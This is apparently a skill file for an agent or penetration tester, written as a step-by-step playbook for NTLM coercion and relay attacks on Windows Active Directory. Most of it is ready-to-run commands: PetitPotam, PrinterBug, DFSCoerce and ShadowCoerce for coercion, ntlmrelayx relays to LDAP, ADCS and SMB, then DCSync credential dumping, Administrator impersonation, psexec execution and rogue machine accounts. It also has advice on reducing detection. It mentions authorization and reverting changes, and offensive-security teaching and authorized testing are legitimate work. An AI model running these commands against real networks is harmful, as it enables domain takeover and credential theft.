---
name: ad-coercion-relay
description: Force a Windows machine to authenticate to you and relay that authentication — PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce/MS-DFSNM, ShadowCoerce, WebDAV coercion, and ntlmrelayx to SMB, LDAP/LDAPS (RBCD and shadow credentials), ADCS HTTP enrollment (ESC8), and MSSQL. Use when SMB signing or LDAP channel binding is not enforced, or when a machine account's authentication is needed to escalate.
---

# Coercion and NTLM relay

Read `ad-engagement-contract`. Relay is **STATE-CHANGING** the moment it writes RBCD, shadow credentials or enrolls a certificate — authorize, record prior values, revert.

## 1. Is relay even possible? (check before anything)

```bash
# hosts WITHOUT SMB signing required -> relay targets
netexec smb <cidr> --gen-relay-list relay-targets.txt
# LDAP signing / channel binding on the DC
netexec ldap <dc> -u <user> -p <pass> -M ldap-checker
```

| Defense in place | What it kills |
|---|---|
| SMB signing required | relay → SMB |
| LDAP signing + channel binding (EPA) | relay → LDAP/LDAPS |
| EPA on the CA web enrollment | ESC8 |
| Disabled WebClient service | WebDAV/HTTP coercion |

If everything is enforced, that is a **good-posture finding** — report it with the receipt and move on.

## 2. Coercion primitives — make a machine authenticate to you

```bash
# MS-EFSR (PetitPotam) — often works unauthenticated on unpatched DCs
petitpotam.py -d corp.local -u <user> -p <pass> <attacker-ip> <victim-dc>
coercer coerce -u <user> -p <pass> -d corp.local -l <attacker-ip> -t <victim>   # tries every known method
# MS-RPRN (PrinterBug) — needs any domain user
printerbug.py 'corp.local/<user>:<pass>@<victim>' <attacker-ip>
# MS-DFSNM (DFSCoerce)
dfscoerce.py -u <user> -p <pass> -d corp.local <attacker-ip> <victim-dc>
# ShadowCoerce (MS-FSRVP)
shadowcoerce.py -u <user> -p <pass> -d corp.local <attacker-ip> <victim>
```

Coerce **over HTTP** instead of SMB when the victim runs the WebClient service — HTTP authentication is not covered by SMB signing and carries to LDAP cleanly:
```bash
# trigger via WebDAV: \\attacker@80\share  (requires WebClient on the victim)
petitpotam.py -d corp.local -u <user> -p <pass> 'attacker@80/x' <victim>
```

## 3. Relay targets, in order of value

```bash
# A. Relay to LDAP -> write RBCD on the victim computer object  (STATE-CHANGING)
impacket-ntlmrelayx -t ldap://<dc> --delegate-access --escalate-user <your-computer>$ -smb2support
# B. Relay to LDAP -> shadow credentials (msDS-KeyCredentialLink)  (STATE-CHANGING)
impacket-ntlmrelayx -t ldaps://<dc> --shadow-credentials --shadow-target '<victim>$'
# C. Relay to ADCS web enrollment = ESC8 -> certificate for the victim machine/DC
impacket-ntlmrelayx -t http://<ca>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# D. Relay to SMB on a host where the coerced account is admin -> SAM/secrets or exec
impacket-ntlmrelayx -tf relay-targets.txt -smb2support -c 'whoami'
# E. Relay to MSSQL
impacket-ntlmrelayx -t mssql://<sql-host> -smb2support -q 'SELECT system_user'
```

Then coerce in a second terminal so the victim authenticates into the running relay.

## 4. What to do with the result

- **ESC8 certificate for a DC** → request a TGT with it, then DCSync:
  ```bash
  certipy auth -pfx dc01.pfx -dc-ip <dc>          # yields TGT + NT hash
  impacket-secretsdump -k -no-pass 'corp.local/DC01$@dc01.corp.local'
  ```
- **RBCD written on a victim computer** → S4U2Self/S4U2Proxy to get a ticket as any user on it:
  ```bash
  impacket-getST -spn cifs/victim.corp.local -impersonate Administrator 'corp.local/ATTACKER$:<pass>'
  KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass victim.corp.local
  ```
- **Shadow credentials** → certificate → TGT → NT hash, same as above (`pywhisker` + `gettgtpkinit` + `getnthash`).
- **Relayed SMB session as a local admin** → `ad-credential-dumping`.

## 5. Adding the attacker computer account

RBCD usually needs a machine account you control:
```bash
impacket-addcomputer -computer-name 'NSPLT01$' -computer-pass '<pass>' -dc-ip <dc> 'corp.local/<user>:<pass>'
```
Requires `ms-DS-MachineAccountQuota > 0`. **STATE-CHANGING** — log it and delete the computer object at the end:
```bash
impacket-addcomputer -computer-name 'NSPLT01$' -delete -dc-ip <dc> 'corp.local/<user>:<pass>'
```

## 6. OPSEC

Relay is loud: 4624 logons from an unexpected source, 5136 on the written attribute, 4886/4887 on certificate issuance, 7045 if you exec. Coercion leaves RPC traces. Keep the window short, coerce once rather than in a loop, and never leave a relay listening unattended on a production segment.

## 7. Findings and artifacts

Report separately: (a) the **coercion** primitive that worked (and which patch level allowed it), (b) the **missing defense** (SMB signing / channel binding / EPA), (c) the **escalation** it produced. Artifacts to name: "machine account", "certificate for DC01$" (**portable**), "TGT for <user>" (**realm**), "local admin on <host>" (**host-local**). `chains_from` the recon finding that proved signing was off.
